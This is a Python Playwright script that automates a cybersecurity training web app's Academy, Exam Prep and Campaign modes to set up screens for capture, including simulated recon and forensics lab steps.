    page.click("#x-check")
    page.wait_for_selector(".ac-diff", timeout=20000)
    page.evaluate("document.querySelector('#x-given')?.scrollIntoView({block: 'start'})")
    page.wait_for_timeout(500)


@recipe("academy-project")
def _ac_project(page):
    shell(page, "localStorage.setItem('ac.briefMin','0');localStorage.setItem('ac.outH','220');localStorage.removeItem('ac.steps.p4');")
    ac_page(page, "project", "'u4'")
    page.wait_for_selector(".ac-psplit")
    page.click("[data-bt=steps]"); page.click("[data-st='0']"); page.click("[data-bt=task]")
    page.wait_for_timeout(400)


@recipe("academy-drill")
def _ac_drill(page):
    ac_page(page, "drill", setup=lambda: api(page, "academy", "drill_start", {"ex": "2.4a"}))
    page.wait_for_selector(".ac-dlv")


@recipe("academy-quiz")
def _ac_quiz(page):
    def setup():
        api(page, "academy", "quiz_start", {"unit": "u6"})
        for _ in range(5):                           # answer any Read & explain questions until a pick-the-output one is up
            if (api(page, "academy", "quiz_view").get("quiz") or {}).get("item", {}).get("type") != "mcq":
                break
            api(page, "academy", "quiz_answer", {"answer": 0})
    ac_page(page, "quiz", setup=setup)
    page.wait_for_selector("#qz-code .CodeMirror")


@recipe("academy-reference")
def _ac_ref(page):
    ac_page(page, "reference")
    page.wait_for_selector(".ac-ref .card")


# ------------------------------------------------------------------------------------------------ Exam Prep
def ep_page(page, nav=None, session=None):
    """Open Exam Prep (coach drawer closed). session: a function that starts something through the API before the mode opens."""
    shell(page, "localStorage.setItem('ep.drawerOpen','0');")
    try:
        api(page, "examprep", "pbq_leave")                  # clears any PBQ or set in progress
    except Exception:
        pass
    if session:
        session(page)
    to_mode(page, "examprep")
    page.add_style_tag(content="#toasts{display:none !important}")
    if nav:
        page.click(f".ep-nav .nav-it[data-p={nav}]")
        page.wait_for_timeout(700)


@recipe("examprep-home")
def _ep_home(page):
    ep_page(page)
    page.wait_for_selector(".ep-ready .rt")


@recipe("examprep-practice")
def _ep_practice(page):
    ep_page(page, "practice")
    page.wait_for_selector("#pb-go")


@recipe("examprep-mock-run")
def _ep_mock_run(page):
    def start(pg):
        api(pg, "examprep", "set_start", {"mode": "mock", "force": True})
        api(pg, "examprep", "set_flag", {"i": 9})
        for i in range(7, 12):
            v = api(pg, "examprep", "set_view", {"i": i})
            if v["item"]["t"] == "mcq":
                api(pg, "examprep", "set_answer", {"i": i, "value": [0]})
        api(pg, "examprep", "set_view", {"i": 1})          # a PBQ (original content - the CertMaster questions stay out of the pictures)
    ep_page(page, session=start)
    page.wait_for_selector(".run .secs")


@recipe("examprep-pbq")
def _ep_pbq(page):
    ep_page(page, "pbq")
    page.wait_for_selector(".pbq-it")


@recipe("examprep-pbq-run")
def _ep_pbq_run(page):
    ep_page(page, session=lambda pg: api(pg, "examprep", "pbq_start", {"id": "controls"}))
    page.wait_for_selector(".run .tile")
    tiles = page.locator(".tray .tile")
    tiles.nth(0).click()
    page.click('.slot[data-slot="f1"]')
    page.select_option('select[data-f="t1"]', "Technical")
    page.wait_for_timeout(300)


def _lab_open(page, pid):
    ep_page(page, session=lambda pg: api(pg, "examprep", "pbq_start", {"id": pid}))
    page.wait_for_selector("#labpane .lab-con, #labpane .lab-ap")


@recipe("examprep-lab-recon")
def _ep_lab_recon(page):
    import re
    _lab_open(page, "recon_lab")
    dom = re.search(r"website at www\.(\S+?)\.\s", page.inner_text(".scen")).group(1)

    def run(cmd):
        page.fill("#con-cmd", cmd)
        page.press("#con-cmd", "Enter")
        page.wait_for_timeout(150)
        return page.locator("#con-out pre.co").last.inner_text()
    run(f"whois {dom}")
    web = re.findall(r"Address: (\S+)", run(f"nslookup www.{dom}"))[-1]
    run(f"nmap --top-ports 50 {web.rsplit('.', 1)[0]}.0/24")
    page.fill('input[data-f="q2"]', web)
    page.evaluate("document.querySelector('#con-out').scrollTop = 0")
    page.evaluate("[...document.querySelectorAll('#con-out pre.co')][2].scrollIntoView({block: 'start'})")


@recipe("examprep-lab-autopsy")
def _ep_lab_autopsy(page):
    import re
    _lab_open(page, "autopsy_lab")
    L = "#labpane"
    ins = page.inner_text(".instr")
    case = re.search(r"name (\S+) \(no spaces\)", ins).group(1)
    num = re.search(r"case number (\d+)", ins).group(1)
    need = re.search(r"only these ingest modules: (.+?)\. Then", ins).group(1).split(", ")
    page.click(f"{L} .ap-welcome button.primary")
    page.fill(f'{L} input[data-w="name"]', case)
    page.fill(f'{L} input[data-w="dir"]', "D:\\Cases")
    page.click(f'{L} [data-a="next"]')
    page.fill(f'{L} input[data-w="num"]', num)
    page.fill(f'{L} input[data-w="examiner"]', "J. Analyst")
    page.click(f'{L} [data-a="next"]')
    page.click(f'{L} [data-a="next"]')
    page.click(f'{L} [data-a="browse"]')
    page.click(f'{L} .ap-bf >> text=wh2-ws04.vhd')
    page.click(f'{L} [data-a="next"]')
    page.click(f'{L} [data-a="deselall"]')
    for m in need:
        page.check(f'{L} input[data-m="{m}"]')
    page.click(f'{L} [data-a="next"]')
    page.wait_for_selector(f'{L} [data-a="next"]:not([disabled])', timeout=5000)
    page.click(f'{L} [data-a="next"]')
    page.click(f'{L} .tn:has-text("Users") >> nth=0')               # collapse the user folders back out of the way
    page.click(f'{L} .tn:has-text("Users") .tw >> nth=0')
    page.click(f'{L} .tn:has-text("Extracted Content") >> nth=0')
    page.click(f'{L} .tn:has-text("EXIF Metadata") >> nth=0')
    page.click(f'{L} .ap-t tr[data-r] >> nth=0')
    page.wait_for_timeout(300)


@recipe("examprep-result")
def _ep_result(page):
    def start(pg):
        api(pg, "examprep", "set_start", {"mode": "practice", "n": 10, "pool": "game", "instant": False})   # game questions only, for the same reason
        for i in range(10):
            v = api(pg, "examprep", "set_view", {"i": i})
            it = v["item"]
            api(pg, "examprep", "set_answer", {"i": i, "value": [0] if i % 3 else [1]})
            del it
    ep_page(page, session=start)
    page.wait_for_selector("#x-end")
    page.click("#x-end")
    page.wait_for_selector("#nv-fin")
    page.click("#nv-fin")
    page.wait_for_selector(".result .rbig")
    page.wait_for_timeout(400)


# ------------------------------------------------------------------------------------------------ Campaign
P1_GOOD = [("say", "v_callback"), ("say", "q_approved"), ("say", "q_unusual"), ("say", "a_deny"), ("account", "revoke"), ("account", "reset")]


def cp_page(page, setup=None):
    shell(page, "localStorage.setItem('cp.drawerOpen','0'); localStorage.setItem('cp.objOpen','1');")
    api(page, "campaign", "reset", {"confirm": "RESET"})
    if setup:
        setup(page)
    to_mode(page, "campaign")
    page.add_style_tag(content="#toasts{display:none !important}")


def _cp_play_p1(pg, finish=True):
    api(pg, "campaign", "start", {"beat": "p1"})
    api(pg, "campaign", "act", {"op": "seen_brief"})
    for op, k in P1_GOOD:
        api(pg, "campaign", "act", {"op": op, "id": k} if op == "say" else {"op": op, "action": k})
    api(pg, "campaign", "act", {"op": "ticket", "values": {"category": "Security incident", "priority": "P2 - High", "route": "Escalate to the SOC",
                                "ip": "203.0.113.47", "notes": "Rosa approved one push at 06:52 CDT from 203.0.113.47. Revoked sessions and reset the password."}})
    if finish:
        api(pg, "campaign", "finish")


@recipe("campaign-home")
def _cp_home(page):
    cp_page(page, _cp_play_p1)
    page.wait_for_selector(".cp-beat.st-done")


@recipe("campaign-p1")
def _cp_p1(page):
    def setup(pg):
        api(pg, "campaign", "start", {"beat": "p1"})
        api(pg, "campaign", "act", {"op": "seen_brief"})
        for k in ("q_signing", "q_working"):                # nothing that gives an answer away
            api(pg, "campaign", "act", {"op": "say", "id": k})
    cp_page(page, setup)
    page.wait_for_selector(".hd")
    page.click(".hd-tabs [data-tab=log]")
    page.wait_for_selector(".hd-log")


@recipe("campaign-p2")
def _cp_p2(page):
    def setup(pg):
        _cp_play_p1(pg)
        api(pg, "campaign", "start", {"beat": "p2"})
        api(pg, "campaign", "act", {"op": "seen_brief"})
    cp_page(page, setup)
    page.wait_for_selector(".sc")
    page.click(".sc-tabs [data-tab=search]")
    page.fill("#sq", "index=azuread user=rdelgado result=Success")       # nothing here that the alert doesn't already say
    page.click("#sq-go")
    page.wait_for_selector(".sc-e")


@recipe("campaign-debrief")
def _cp_debrief(page):
    cp_page(page, lambda pg: _cp_play_p1(pg, finish=False))
    page.wait_for_selector("#tk-go")
    page.click("#tk-go")
    page.click("#modal:not(.hidden) button.primary")
    page.wait_for_selector(".cp-deb")


def _cp_ff(pg, upto):
    """Play the campaign up to a beat through the API (model answers from the self test), so a picture can show that beat."""
    import os
    sys_path = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
    import sys
    if sys_path not in sys.path:
        sys.path.insert(0, sys_path)
    from modes.campaign import solve as SV
    from modes.campaign.beats import BY_ID

    class Cx:
        def api(self, a, b=None):
            return api(pg, "campaign", a, b or {})
    hub = api(pg, "campaign", "hub")
    while hub["next"] and hub["next"] != upto:
        bid = hub["next"]
        api(pg, "campaign", "start", {"beat": bid})
        if bid == "p1":
            SV.play_p1(Cx(), {})
        elif bid == "a2":
            SV.play_a2(Cx(), {})
        elif bid == "a4":
            api(pg, "campaign", "act", {"op": "run", "code": SV.MODEL_A4})
        elif bid == "b2":
            api(pg, "campaign", "act", {"op": "run", "code": SV.MODEL_B2})
        elif bid in ("a8", "b9"):              # checkpoints gate the next act: answer them from the pool
            pool = (SV.a8 if bid == "a8" else SV.b9).POOL
            fields = api(pg, "campaign", "view")["desk"]["report"]["fields"]
            api(pg, "campaign", "act", {"op": "answers", "values": {f["id"]: next(q for q in pool if f["label"].split(". ", 1)[1].startswith(q[1][:40]))[2][0]
                                                                     for f in fields}})
        elif BY_ID[bid].META["desk"] == "tabletop":     # every decision needs making before the beat can finish
            while True:
                tt_ = api(pg, "campaign", "view")["desk"]["tt"]
                open_ = [j for j in tt_["injects"] if j["chosen"] is None]
                if not open_:
                    break
                api(pg, "campaign", "act", {"op": "choose", "id": open_[0]["id"], "opt": 0})
        elif bid in ("p2", "a1", "a7"):
            for a in {"p2": ["ca_block", "rule", "warn"], "a1": SV.a1.REQUIRED}.get(bid, []):
                api(pg, "campaign", "act", {"op": "respond", "action": a})
        api(pg, "campaign", "finish")
        hub = api(pg, "campaign", "hub")
    api(pg, "campaign", "start", {"beat": upto})
    api(pg, "campaign", "act", {"op": "seen_brief"})


@recipe("campaign-packet")
def _cp_packet(page):
    cp_page(page, lambda pg: _cp_ff(pg, "a3"))
    page.wait_for_selector("#pk-list tr[data-no]")
    page.fill("#pk-f", "tls")
    page.click("#pk-go")
    page.wait_for_timeout(600)
    page.click("#pk-list tr[data-no] >> nth=2")
    page.wait_for_timeout(500)
    page.click(".pt-n:has-text('Transport Layer Security') .pt-tw >> nth=0")
    page.wait_for_timeout(300)


@recipe("campaign-script")
def _cp_script(page):
    cp_page(page, lambda pg: _cp_ff(pg, "a4"))
    page.wait_for_selector("#sd-code")
    page.click("#sd-run")
    page.wait_for_selector(".sd-st")


@recipe("campaign-tabs")
def _cp_tabs(page):
    cp_page(page, lambda pg: _cp_ff(pg, "b3"))
    page.wait_for_selector(".tb-obj")
    page.click(".tb-obj tr[data-i]:has-text('Administrator')")
    page.wait_for_timeout(300)


@recipe("campaign-repeater")
def _cp_repeater(page):
    cp_page(page, lambda pg: _cp_ff(pg, "b4"))
    page.wait_for_selector("#rp-raw")
    page.click("#rp-send")
    page.wait_for_selector(".rp-resp:has-text('token')")


@recipe("campaign-timeline")
def _cp_timeline(page):
    cp_page(page, lambda pg: _cp_ff(pg, "b6"))
    page.wait_for_selector(".tb-rec")
    page.fill("#tb-q", "Browser")
    page.wait_for_timeout(600)
    page.click(".tb-t tr[data-i] >> nth=0")
    page.wait_for_timeout(300)


@recipe("campaign-tabletop")
def _cp_tabletop(page):
    cp_page(page, lambda pg: _cp_ff(pg, "b7"))
    page.wait_for_selector(".tt-inj.open")


@recipe("campaign-form")
def _cp_form(page):
    cp_page(page, lambda pg: _cp_ff(pg, "a6"))
    page.wait_for_selector(".fd-form")

